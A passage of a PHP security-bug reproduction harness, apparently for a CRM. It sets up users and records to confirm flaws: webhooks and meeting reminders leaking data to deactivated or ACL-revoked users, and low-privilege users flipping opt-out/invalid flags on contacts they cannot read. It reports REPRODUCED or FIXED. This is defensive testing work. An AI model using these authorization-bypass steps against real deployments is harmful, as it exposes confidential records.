        ], CreateParams::create())->getEntity();

        $afterDeactivateDeliveries = $runQueueForFreshCron(200);
        $exfiltratedPreQueued = false;
        $exfiltratedSecret = false;
        foreach ($afterDeactivateDeliveries as $d) {
            if (str_contains($d['payloadJson'], $preQueuedSecretName)) {
                $exfiltratedPreQueued = true;
            }
            if (str_contains($d['payloadJson'], $secretAccountName)) {
                $exfiltratedSecret = true;
            }
        }

        $preQueuedStatus = $fetchQueueStatus($preQueuedAccount->getId());
        $secretQueueStatus = $fetchQueueStatus($secretAccount->getId());
    } finally {
        // Disable webhook so subsequent tests creating Accounts do not enqueue unrelated webhook items.
        // Guard existence and catch NotFound in case a fix drops/deletes deactivated users' webhooks.
        try {
            if ($em->getEntityById(Webhook::ENTITY_TYPE, $webhookId) !== null) {
                $webhookSvc->update($webhookId, (object) ['isActive' => false], UpdateParams::create());
            }
        } catch (NotFound|RuntimeException) {
            // Best-effort cleanup.
        }
    }

    $blockedStatuses = ['deleted', WebhookQueueItem::STATUS_FAILED];
    $preQueuedPrimed = $preQueuedBeforeDeactivateStatus === WebhookQueueItem::STATUS_PENDING;
    if (!$controlDelivered || !$preQueuedPrimed) {
        $status = 'ERROR';
    } elseif ($exfiltratedPreQueued || $exfiltratedSecret) {
        $status = 'REPRODUCED';
    } elseif (
        in_array($preQueuedStatus, $blockedStatuses, true)
        && in_array($secretQueueStatus, $blockedStatuses, true)
    ) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_15_ID,
        'status' => $status,
        'expected' => 'Active API user receives Account.create webhook (positive control), while deactivating '
            . 'the API user stops Webhook\\Queue from delivering BOTH already-Pending webhook_queue_item rows '
            . 'and post-deactivation secret Accounts and purges/fails their queue items (not stuck Pending).',
        'actual' => sprintf(
            'controlDelivered=%s (count=%d), preQueuedPrimed=%s (%s); afterDeactivate: preQueuedExfil=%s '
            . '(status=%s), postDeactivateExfil=%s (status=%s, deliveries=%d).',
            $controlDelivered ? 'YES' : 'NO',
            count($controlDeliveries),
            $preQueuedPrimed ? 'YES' : 'NO',
            $preQueuedBeforeDeactivateStatus,
            $exfiltratedPreQueued ? 'YES' : 'NO',
            $preQueuedStatus,
            $exfiltratedSecret ? 'YES' : 'NO',
            $secretQueueStatus,
            count($afterDeactivateDeliveries),
        ),
        'evidence' => [
            'apiUserId' => $apiUserId,
            'webhookId' => $webhookId,
            'controlDelivered' => $controlDelivered,
            'controlDeliveryCount' => count($controlDeliveries),
            'preQueuedBeforeDeactivateStatus' => $preQueuedBeforeDeactivateStatus,
            'exfiltratedPreQueued' => $exfiltratedPreQueued,
            'preQueuedStatus' => $preQueuedStatus,
            'exfiltratedSecret' => $exfiltratedSecret,
            'afterDeactivateDeliveryCount' => count($afterDeactivateDeliveries),
            'secretQueueStatus' => $secretQueueStatus,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-16: SubmitPopupReminders (and EmailReminder) neither check $user->isActive() nor
 * $aclManager->checkEntityRead($user, $entity), leaking confidential Meeting titles/times
 * to users whose Meeting read permission was revoked and to deactivated users.
 *
 * @return array<string, mixed>
 */
function runBug16RemindersDeactivatedAndRevokedAclLeak(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_16_ID];
    $password = 'Bug16Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $authEmail = 'bug16-auth@example.com';
    $revokedEmail = 'bug16-revoked@example.com';
    $deactivatedEmail = 'bug16-inactive@example.com';

    $authorizedUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug16_auth',
        $password,
        [
            Meeting::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
    );
    $authorizedUser->set('emailAddress', $authEmail);
    $em->saveEntity($authorizedUser);

    $revokedUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug16_revoked',
        $password,
        [
            Meeting::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
            ],
        ],
    );
    $revokedUser->set('emailAddress', $revokedEmail);
    $em->saveEntity($revokedUser);

    $deactivatedUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug16_inactive',
        $password,
        [
            Meeting::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
    );
    $deactivatedUser->set('emailAddress', $deactivatedEmail);
    $deactivatedUser->set(User::FIELD_IS_ACTIVE, false);
    $em->saveEntity($deactivatedUser);
    $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($deactivatedUser);

    $utc = new DateTimeZone('UTC');
    $now = new DateTimeImmutable('now', $utc);
    $startAt = $now->modify('+10 minutes')->format('Y-m-d H:i:s');
    $endAt = $now->modify('+70 minutes')->format('Y-m-d H:i:s');
    $remindAt = $now->modify('-2 minutes')->format('Y-m-d H:i:s');

    $secretMeetingName = 'BUG16_CONFIDENTIAL_BOARD_MEETING';
    $meeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => $secretMeetingName,
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => $startAt,
        'dateEnd' => $endAt,
        'usersIds' => [$authorizedUser->getId(), $revokedUser->getId(), $deactivatedUser->getId()],
    ]);

    // Sanity check: revokedUser truly has no read access to the Meeting.
    /** @var AclManager $aclManager */
    $aclManager = $setupApp->getContainer()->getByClass(AclManager::class);
    $revokedCanRead = $aclManager->checkEntityRead($revokedUser, $meeting);

    foreach ([$authorizedUser->getId(), $revokedUser->getId(), $deactivatedUser->getId()] as $uid) {
        $em->createEntity(Reminder::ENTITY_TYPE, [
            'entityType' => Meeting::ENTITY_TYPE,
            'entityId' => $meeting->getId(),
            'type' => Reminder::TYPE_POPUP,
            'userId' => $uid,
            'startAt' => $startAt,
            'remindAt' => $remindAt,
            'isSubmitted' => false,
        ]);
        $em->createEntity(Reminder::ENTITY_TYPE, [
            'entityType' => Meeting::ENTITY_TYPE,
            'entityId' => $meeting->getId(),
            'type' => Reminder::TYPE_EMAIL,
            'userId' => $uid,
            'startAt' => $startAt,
            'remindAt' => $remindAt,
            'isSubmitted' => false,
        ]);
    }

    $restoreSmtp = reproEnableTempSystemSmtp($setupApp, 'bug16-system@example.com', [
        'useWebSocket' => true,
    ]);

    $receivedByUser = [];
    $httpPopupReceivedByUser = [];
    $emailReceivedByAddress = [];
    try {
        // Channel 1: SubmitPopupReminders (WebSocket popup reminders).
        $cronApp = new Application($applicationParams);
        $cronApp->setupSystemUser();

        $wsSender = new class () implements WebSocketSender {
            /** @var list<string> */
            public array $messages = [];

            public function send(string $message): void
            {
                $this->messages[] = $message;
            }
        };

        /** @var WebSocketSubmission $submission */
        $submission = $cronApp->getInjectableFactory()->createWith(WebSocketSubmission::class, [
            'sender' => $wsSender,
        ]);
        /** @var SubmitPopupReminders $job */
        $job = $cronApp->getInjectableFactory()->createWith(SubmitPopupReminders::class, [
            'webSocketSubmission' => $submission,
        ]);
        $job->run();

        foreach ($wsSender->messages as $rawMsg) {
            $decoded = json_decode($rawMsg, true);
            if (!is_array($decoded)) {
                continue;
            }
            $uid = isset($decoded['userId']) && is_string($decoded['userId']) ? $decoded['userId'] : '';
            if ($uid !== '' && str_contains($rawMsg, $secretMeetingName)) {
                $receivedByUser[$uid] = true;
            }
        }

        // Channel 3: Default HTTP polling PopupNotificationsProvider::get($user) (used when useWebSocket=false).
        // Seed a fresh set of Popup reminders right after Channel 1 so Channel 1 & Channel 3 never interfere.
        foreach ([$authorizedUser->getId(), $revokedUser->getId(), $deactivatedUser->getId()] as $uid) {
            $em->createEntity(Reminder::ENTITY_TYPE, [
                'entityType' => Meeting::ENTITY_TYPE,
                'entityId' => $meeting->getId(),
                'type' => Reminder::TYPE_POPUP,
                'userId' => $uid,
                'startAt' => $startAt,
                'remindAt' => $remindAt,
                'isSubmitted' => false,
            ]);
        }
        $httpPopupApp = new Application($applicationParams);
        $httpPopupApp->setupSystemUser();
        /** @var PopupNotificationsProvider $popupProvider */
        $popupProvider = $httpPopupApp->getInjectableFactory()->create(PopupNotificationsProvider::class);
        foreach ([$authorizedUser, $revokedUser, $deactivatedUser] as $targetUser) {
            /** @var ?User $reloadedTarget */
            $reloadedTarget = $em->getRDBRepositoryByClass(User::class)->getById($targetUser->getId());
            if ($reloadedTarget === null) {
                continue;
            }
            foreach ($popupProvider->get($reloadedTarget) as $item) {
                $encodedItem = json_encode($item->getData(), JSON_THROW_ON_ERROR);
                if (str_contains($encodedItem, $secretMeetingName)) {
                    $httpPopupReceivedByUser[$reloadedTarget->getId()] = true;
                }
            }
        }

        // Channel 2: SendEmailReminders -> EmailReminder -> real EmailSender -> real Sender -> TransportInterface capture.
        $smtpCapture = reproCreateSmtpCapture($applicationParams);
        $emailCronApp = new Application($smtpCapture['params']);
        $emailCronApp->setupSystemUser();

        /** @var SendEmailReminders $emailJob */
        $emailJob = $emailCronApp->getInjectableFactory()->create(SendEmailReminders::class);
        $emailJob->run();

        foreach (($smtpCapture['getDeliveries'])() as $mail) {
            if (
                !str_contains($mail['subject'], $secretMeetingName)
                && !str_contains($mail['htmlBody'], $secretMeetingName)
                && !str_contains($mail['textBody'], $secretMeetingName)
            ) {
                continue;
            }
            foreach ($mail['to'] as $toAddress) {
                $emailReceivedByAddress[strtolower($toAddress)] = true;
            }
        }
    } finally {
        $restoreSmtp();
    }

    $popupControlReceived = isset($receivedByUser[$authorizedUser->getId()]);
    $popupRevokedLeaked = isset($receivedByUser[$revokedUser->getId()]);
    $popupDeactivatedLeaked = isset($receivedByUser[$deactivatedUser->getId()]);

    $httpPopupControlReceived = isset($httpPopupReceivedByUser[$authorizedUser->getId()]);
    $httpPopupRevokedLeaked = isset($httpPopupReceivedByUser[$revokedUser->getId()]);
    $httpPopupDeactivatedLeaked = isset($httpPopupReceivedByUser[$deactivatedUser->getId()]);

    $emailControlReceived = isset($emailReceivedByAddress[$authEmail]);
    $emailRevokedLeaked = isset($emailReceivedByAddress[$revokedEmail]);
    $emailDeactivatedLeaked = isset($emailReceivedByAddress[$deactivatedEmail]);

    if (!$popupControlReceived || !$httpPopupControlReceived || !$emailControlReceived || $revokedCanRead) {
        $status = 'ERROR';
    } elseif (
        $popupRevokedLeaked
        || $popupDeactivatedLeaked
        || $httpPopupRevokedLeaked
        || $httpPopupDeactivatedLeaked
        || $emailRevokedLeaked
        || $emailDeactivatedLeaked
    ) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_16_ID,
        'status' => $status,
        'expected' => 'Authorized active attendee receives WebSocket popup, HTTP PopupNotificationsProvider, and '
            . 'email reminders (positive controls), while BOTH revoked-ACL (Meeting read=no) and deactivated '
            . '(isActive=false) users are blocked across all 3 reminder channels.',
        'actual' => sprintf(
            'revokedAclCanRead=%s; wsPopup[ctrl=%s, rev=%s, deact=%s]; '
            . 'httpPopup[ctrl=%s, rev=%s, deact=%s]; email[ctrl=%s, rev=%s, deact=%s].',
            $revokedCanRead ? 'true' : 'false',
            $popupControlReceived ? 'YES' : 'NO',
            $popupRevokedLeaked ? 'YES' : 'NO',
            $popupDeactivatedLeaked ? 'YES' : 'NO',
            $httpPopupControlReceived ? 'YES' : 'NO',
            $httpPopupRevokedLeaked ? 'YES' : 'NO',
            $httpPopupDeactivatedLeaked ? 'YES' : 'NO',
            $emailControlReceived ? 'YES' : 'NO',
            $emailRevokedLeaked ? 'YES' : 'NO',
            $emailDeactivatedLeaked ? 'YES' : 'NO',
        ),
        'evidence' => [
            'meetingId' => $meeting->getId(),
            'revokedAclCanRead' => $revokedCanRead,
            'popupControlReceived' => $popupControlReceived,
            'popupRevokedLeaked' => $popupRevokedLeaked,
            'popupDeactivatedLeaked' => $popupDeactivatedLeaked,
            'httpPopupControlReceived' => $httpPopupControlReceived,
            'httpPopupRevokedLeaked' => $httpPopupRevokedLeaked,
            'httpPopupDeactivatedLeaked' => $httpPopupDeactivatedLeaked,
            'emailControlReceived' => $emailControlReceived,
            'emailRevokedLeaked' => $emailRevokedLeaked,
            'emailDeactivatedLeaked' => $emailDeactivatedLeaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-17: EmailAddress/Saver & PhoneNumber/Saver silently wipe shared opt_out/invalid flags
 * on benign scalar PUTs AND skip AccessChecker::checkEdit() on scalar opt-out/invalid flags,
 * letting low-privilege users tamper with unreadable Contacts' email/phone flags.
 *
 * @return array<string, mixed>
 */
function runBug17EmailPhoneScalarWipeAndAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_17_ID];
    $password = 'Bug17Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var ServiceContainer $adminServices */
    $adminServices = $adminApp->getContainer()->get('recordServiceContainer');
    $contactSvc = $adminServices->get(Contact::ENTITY_TYPE);

    // Sub-check A: Contact A starts with its own address/phone; Contact B owns shared opted-out/invalid
    // email & phone. Benign scalar PUT on Contact A switching to the shared address/phone (no *Data,
    // no optOut/invalid flags) silently resets opt_out=1, invalid=1 to 0, 0 on both email_address and phone_number.
    $sharedEmail = 'bug17-shared@example.com';
    $sharedPhone = '+15550170001';
    $contactSvc->create((object) [
        'firstName' => 'Bug17',
        'lastName' => 'SharedOwnerB',
        'emailAddressData' => [
            (object) [
                'emailAddress' => $sharedEmail,
                'primary' => true,
                'optOut' => true,
                'invalid' => true,
            ],
        ],
        'phoneNumberData' => [
            (object) [
                'phoneNumber' => $sharedPhone,
                'type' => 'Mobile',
                'primary' => true,
                'optOut' => true,
                'invalid' => true,
            ],
        ],
    ], CreateParams::create()->withSkipDuplicateCheck());

    $contactA = $contactSvc->create((object) [
        'firstName' => 'Bug17',
        'lastName' => 'ScalarEditorA',
        'emailAddress' => 'bug17-initial-a@example.com',
        'phoneNumber' => '+15550170099',
    ], CreateParams::create()->withSkipDuplicateCheck());

    $emailBefore = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM email_address WHERE lower = '{$sharedEmail}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $phoneBefore = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM phone_number WHERE name = '{$sharedPhone}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);

    $setupAValid = is_array($emailBefore) && (int) $emailBefore['opt_out'] === 1 && (int) $emailBefore['invalid'] === 1
        && is_array($phoneBefore) && (int) $phoneBefore['opt_out'] === 1 && (int) $phoneBefore['invalid'] === 1;

    // Benign scalar update sending only emailAddress & phoneNumber (no *Data, no optOut/invalid flags).
    $contactSvc->update($contactA->getId(), (object) [
        'emailAddress' => $sharedEmail,
        'phoneNumber' => $sharedPhone,
    ], UpdateParams::create());

    $emailAfterA = $em->getSqlExecutor()
        ->execute("SELECT id, opt_out, invalid FROM email_address WHERE lower = '{$sharedEmail}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $phoneAfterA = $em->getSqlExecutor()
        ->execute("SELECT id, opt_out, invalid FROM phone_number WHERE name = '{$sharedPhone}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);

    $pdo17 = $em->getPDO();
    $contactALinkedToSharedEmail = false;
    $contactALinkedToSharedPhone = false;
    if (is_array($emailAfterA) && isset($emailAfterA['id'])) {
        $stE = $pdo17->prepare(
            "SELECT COUNT(*) FROM entity_email_address WHERE entity_type = 'Contact' AND entity_id = ?"
            . ' AND email_address_id = ? AND deleted = 0'
        );
        $stE->execute([$contactA->getId(), (string) $emailAfterA['id']]);
        $contactALinkedToSharedEmail = (int) $stE->fetchColumn() === 1;
    }
    if (is_array($phoneAfterA) && isset($phoneAfterA['id'])) {
        $stP = $pdo17->prepare(
            "SELECT COUNT(*) FROM entity_phone_number WHERE entity_type = 'Contact' AND entity_id = ?"
            . ' AND phone_number_id = ? AND deleted = 0'
        );
        $stP->execute([$contactA->getId(), (string) $phoneAfterA['id']]);
        $contactALinkedToSharedPhone = (int) $stP->fetchColumn() === 1;
    }

    $afterARowsExist = is_array($emailAfterA)
        && is_array($phoneAfterA)
        && $contactALinkedToSharedEmail
        && $contactALinkedToSharedPhone;
    $emailWiped = is_array($emailAfterA) && ((int) $emailAfterA['opt_out'] !== 1 || (int) $emailAfterA['invalid'] !== 1);
    $phoneWiped = is_array($phoneAfterA) && ((int) $phoneAfterA['opt_out'] !== 1 || (int) $phoneAfterA['invalid'] !== 1);

    // Sub-check B1 & B2: Low-priv user (Lead create/edit=own, Contact read/edit=no) is blocked on
    // emailAddressData (positive ACL control), yet flips unreadable CEO Contacts' opt_out/invalid via
    // scalar attributes on BOTH storePrimaryNotEmpty() (B1: create with email/phone + flags) AND
    // storePrimaryNotChanged() (B2: update flags only while leaving email/phone unchanged).
    $ceoEmail = 'bug17-ceo@example.com';
    $ceoPhone = '+15550170002';
    $contactSvc->create((object) [
        'firstName' => 'Bug17',
        'lastName' => 'CeoTarget',
        'emailAddressData' => [
            (object) [
                'emailAddress' => $ceoEmail,
                'primary' => true,
                'optOut' => false,
                'invalid' => false,
            ],
        ],
        'phoneNumberData' => [
            (object) [
                'phoneNumber' => $ceoPhone,
                'type' => 'Office',
                'primary' => true,
                'optOut' => false,
                'invalid' => false,
            ],
        ],
    ], CreateParams::create()->withSkipDuplicateCheck());

    $ceoEmail2 = 'bug17-ceo2@example.com';
    $ceoPhone2 = '+15550170003';
    $contactSvc->create((object) [
        'firstName' => 'Bug17',
        'lastName' => 'CeoTargetUpdate',
        'emailAddressData' => [
            (object) [
                'emailAddress' => $ceoEmail2,
                'primary' => true,
                'optOut' => false,
                'invalid' => false,
            ],
        ],
        'phoneNumberData' => [
            (object) [
                'phoneNumber' => $ceoPhone2,
                'type' => 'Office',
                'primary' => true,
                'optOut' => false,
                'invalid' => false,
            ],
        ],
    ], CreateParams::create()->withSkipDuplicateCheck());

    $lowUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug17_low',
        $password,
        [
            Lead::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
            ],
            Contact::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
            ],
        ],
    );

    $lowApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug17_low', $password);
    /** @var ServiceContainer $lowServices */
    $lowServices = $lowApp->getContainer()->get('recordServiceContainer');
    $lowLeadSvc = $lowServices->get(Lead::ENTITY_TYPE);

    // Positive ACL control: array emailAddressData must NOT flip CEO's opt_out.
    $lowLeadSvc->create((object) [
        'firstName' => 'Bug17',
        'lastName' => 'ControlArray',
        'assignedUserId' => $lowUser->getId(),
        'emailAddressData' => [
            (object) [
                'emailAddress' => $ceoEmail,
                'primary' => true,
                'optOut' => true,
                'invalid' => false,
            ],
        ],
    ], CreateParams::create()->withSkipDuplicateCheck());

    $rawArrayControl = $em->getSqlExecutor()
        ->execute("SELECT opt_out FROM email_address WHERE lower = '{$ceoEmail}' AND deleted = 0")
        ->fetchColumn();
    $arrayControlRowExists = $rawArrayControl !== false;
    $ceoEmailAfterArrayControl = $arrayControlRowExists ? (int) $rawArrayControl : -1;
    $arrayAclControlPassed = $arrayControlRowExists && $ceoEmailAfterArrayControl === 0;

    // Positive control: low-priv user CAN toggle all 4 scalar flags on their OWN exclusive Lead.
    $ownLeadEmail = 'bug17-own-lead@example.com';
    $ownLeadPhone = '+15550170088';
    $ownLead = $lowLeadSvc->create((object) [
        'firstName' => 'Bug17',
        'lastName' => 'OwnScalarControl',
        'assignedUserId' => $lowUser->getId(),
        'emailAddress' => $ownLeadEmail,
        'phoneNumber' => $ownLeadPhone,
    ], CreateParams::create()->withSkipDuplicateCheck())->getEntity();

    // Guard against leaked opt_out/invalid rows across --skip-install runs: pre-update flags MUST start at 0.
    $ownEmailBefore = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM email_address WHERE lower = '{$ownLeadEmail}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $ownPhoneBefore = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM phone_number WHERE name = '{$ownLeadPhone}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $ownScalarPreStateClean = is_array($ownEmailBefore)
        && (int) $ownEmailBefore['opt_out'] === 0
        && (int) $ownEmailBefore['invalid'] === 0
        && is_array($ownPhoneBefore)
        && (int) $ownPhoneBefore['opt_out'] === 0
        && (int) $ownPhoneBefore['invalid'] === 0;

    $lowLeadSvc->update($ownLead->getId(), (object) [
        'emailAddressIsOptedOut' => true,
        'emailAddressIsInvalid' => true,
        'phoneNumberIsOptedOut' => true,
        'phoneNumberIsInvalid' => true,
    ], UpdateParams::create());

    $ownEmailRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM email_address WHERE lower = '{$ownLeadEmail}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $ownPhoneRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM phone_number WHERE name = '{$ownLeadPhone}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $ownScalarPositivePassed = $ownScalarPreStateClean
        && is_array($ownEmailRow)
        && (int) $ownEmailRow['opt_out'] === 1
        && (int) $ownEmailRow['invalid'] === 1
        && is_array($ownPhoneRow)
        && (int) $ownPhoneRow['opt_out'] === 1
        && (int) $ownPhoneRow['invalid'] === 1;

    // Sub-check B1 (storePrimaryNotEmpty): all 4 scalar flags on create against unreadable CEO Contact.
    // Catch Forbidden so a strict fix rejecting unauthorized opt-out/invalid flags reports FIXED, not ERROR.
    try {
        $lowLeadSvc->create((object) [
            'firstName' => 'Bug17',
            'lastName' => 'ScalarBypass',
            'assignedUserId' => $lowUser->getId(),
            'emailAddress' => $ceoEmail,
            'emailAddressIsOptedOut' => true,
            'emailAddressIsInvalid' => true,
            'phoneNumber' => $ceoPhone,
            'phoneNumberIsOptedOut' => true,
            'phoneNumberIsInvalid' => true,
        ], CreateParams::create()->withSkipDuplicateCheck());
    } catch (Forbidden) {
        // Strict ACL rejection on unauthorized flag mutation is valid fixed behavior.
    }

    $b1EmailRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM email_address WHERE lower = '{$ceoEmail}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $b1PhoneRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM phone_number WHERE name = '{$ceoPhone}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $b1RowsExist = is_array($b1EmailRow) && is_array($b1PhoneRow);
    $ceoEmailOptOutAfterScalar = is_array($b1EmailRow) ? (int) $b1EmailRow['opt_out'] : -1;
    $ceoEmailInvalidAfterScalar = is_array($b1EmailRow) ? (int) $b1EmailRow['invalid'] : -1;
    $ceoPhoneOptOutAfterScalar = is_array($b1PhoneRow) ? (int) $b1PhoneRow['opt_out'] : -1;
    $ceoPhoneInvalidAfterScalar = is_array($b1PhoneRow) ? (int) $b1PhoneRow['invalid'] : -1;
    $scalarCreateAclBypassed = $ceoEmailOptOutAfterScalar === 1
        || $ceoEmailInvalidAfterScalar === 1
        || $ceoPhoneOptOutAfterScalar === 1
        || $ceoPhoneInvalidAfterScalar === 1;

    // Sub-check B2 (storePrimaryNotChanged): existing Lead already holds CEO #2's email & phone;
    // low-priv user updates ALL 4 scalar flags (without changing emailAddress/phoneNumber).
    $existingLead = $lowLeadSvc->create((object) [
        'firstName' => 'Bug17',
        'lastName' => 'ExistingForNotChanged',
        'assignedUserId' => $lowUser->getId(),
        'emailAddress' => $ceoEmail2,
        'phoneNumber' => $ceoPhone2,
    ], CreateParams::create()->withSkipDuplicateCheck())->getEntity();

    $b2InitEmailRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM email_address WHERE lower = '{$ceoEmail2}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $b2InitPhoneRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM phone_number WHERE name = '{$ceoPhone2}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $setupB2Valid = is_array($b2InitEmailRow)
        && (int) $b2InitEmailRow['opt_out'] === 0
        && (int) $b2InitEmailRow['invalid'] === 0
        && is_array($b2InitPhoneRow)
        && (int) $b2InitPhoneRow['opt_out'] === 0
        && (int) $b2InitPhoneRow['invalid'] === 0;

    try {
        $lowLeadSvc->update($existingLead->getId(), (object) [
            'emailAddressIsOptedOut' => true,
            'emailAddressIsInvalid' => true,
            'phoneNumberIsOptedOut' => true,
            'phoneNumberIsInvalid' => true,
        ], UpdateParams::create());
    } catch (Forbidden) {
        // Strict ACL rejection on unauthorized flag mutation is valid fixed behavior.
    }

    $b2EmailRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM email_address WHERE lower = '{$ceoEmail2}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $b2PhoneRow = $em->getSqlExecutor()
        ->execute("SELECT opt_out, invalid FROM phone_number WHERE name = '{$ceoPhone2}' AND deleted = 0")
        ->fetch(\PDO::FETCH_ASSOC);
    $b2RowsExist = is_array($b2EmailRow) && is_array($b2PhoneRow);
    $ceoEmail2OptOutAfterUpdate = is_array($b2EmailRow) ? (int) $b2EmailRow['opt_out'] : -1;
    $ceoEmail2InvalidAfterUpdate = is_array($b2EmailRow) ? (int) $b2EmailRow['invalid'] : -1;
    $ceoPhone2OptOutAfterUpdate = is_array($b2PhoneRow) ? (int) $b2PhoneRow['opt_out'] : -1;
    $ceoPhone2InvalidAfterUpdate = is_array($b2PhoneRow) ? (int) $b2PhoneRow['invalid'] : -1;
    $scalarUpdateAclBypassed = $ceoEmail2OptOutAfterUpdate === 1
        || $ceoEmail2InvalidAfterUpdate === 1
        || $ceoPhone2OptOutAfterUpdate === 1
        || $ceoPhone2InvalidAfterUpdate === 1;

    if (
        !$setupAValid
        || !$afterARowsExist
        || !$arrayAclControlPassed
        || !$ownScalarPositivePassed
        || !$b1RowsExist
        || !$setupB2Valid
        || !$b2RowsExist
    ) {
        $status = 'ERROR';
    } elseif ($emailWiped || $phoneWiped || $scalarCreateAclBypassed || $scalarUpdateAclBypassed) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_17_ID,
        'status' => $status,
        'expected' => 'Benign scalar emailAddress/phoneNumber PUT preserves existing opt_out=1/invalid=1 flags; '
            . 'authorized user can toggle all 4 scalar flags on their own Lead (positive control); and low-priv '
            . 'user cannot flip any of the 4 scalar flags on unreadable CEO Contacts in either create or update.',
        'actual' => sprintf(
            'SubCheckA(scalarWipe): emailWiped=%s, phoneWiped=%s; ownScalarControl=%s, arrayControlBlocked=%s; '
            . 'SubCheckB1(create): email[opt=%d,inv=%d], phone[opt=%d,inv=%d]; '
            . 'SubCheckB2(updateNotChanged): email[opt=%d,inv=%d], phone[opt=%d,inv=%d].',
            $emailWiped ? 'YES' : 'NO',
            $phoneWiped ? 'YES' : 'NO',
            $ownScalarPositivePassed ? 'YES' : 'NO',
            $arrayAclControlPassed ? 'YES' : 'NO',
            $ceoEmailOptOutAfterScalar,
            $ceoEmailInvalidAfterScalar,
            $ceoPhoneOptOutAfterScalar,
            $ceoPhoneInvalidAfterScalar,
            $ceoEmail2OptOutAfterUpdate,
            $ceoEmail2InvalidAfterUpdate,
            $ceoPhone2OptOutAfterUpdate,
            $ceoPhone2InvalidAfterUpdate,
        ),
        'evidence' => [
            'setupAValid' => $setupAValid,
            'afterARowsExist' => $afterARowsExist,
            'contactALinkedToSharedEmail' => $contactALinkedToSharedEmail,
            'contactALinkedToSharedPhone' => $contactALinkedToSharedPhone,
            'emailAfterA' => $emailAfterA,
            'phoneAfterA' => $phoneAfterA,
            'emailWiped' => $emailWiped,
            'phoneWiped' => $phoneWiped,
            'ownScalarPositivePassed' => $ownScalarPositivePassed,
            'arrayAclControlPassed' => $arrayAclControlPassed,
            'ceoEmailOptOutAfterScalar' => $ceoEmailOptOutAfterScalar,
            'ceoEmailInvalidAfterScalar' => $ceoEmailInvalidAfterScalar,
            'ceoPhoneOptOutAfterScalar' => $ceoPhoneOptOutAfterScalar,
            'ceoPhoneInvalidAfterScalar' => $ceoPhoneInvalidAfterScalar,
            'scalarCreateAclBypassed' => $scalarCreateAclBypassed,
            'setupB2Valid' => $setupB2Valid,
            'ceoEmail2OptOutAfterUpdate' => $ceoEmail2OptOutAfterUpdate,
            'ceoEmail2InvalidAfterUpdate' => $ceoEmail2InvalidAfterUpdate,
            'ceoPhone2OptOutAfterUpdate' => $ceoPhone2OptOutAfterUpdate,
            'ceoPhone2InvalidAfterUpdate' => $ceoPhone2InvalidAfterUpdate,
            'scalarUpdateAclBypassed' => $scalarUpdateAclBypassed,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-18: LinkCheck::processLinkFields() only checks isAttributeChanged('parentId') and ignores
 * changes to 'parentType', allowing a low-priv user to retarget a Task to an unreadable Opportunity
 * and disclose its secret parentName.
 *
 * @return array<string, mixed>
 */
function runBug18LinkCheckParentTypeChangeBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_18_ID];
    $password = 'Bug18Pass123!';

    /** @var EntityManager $em */
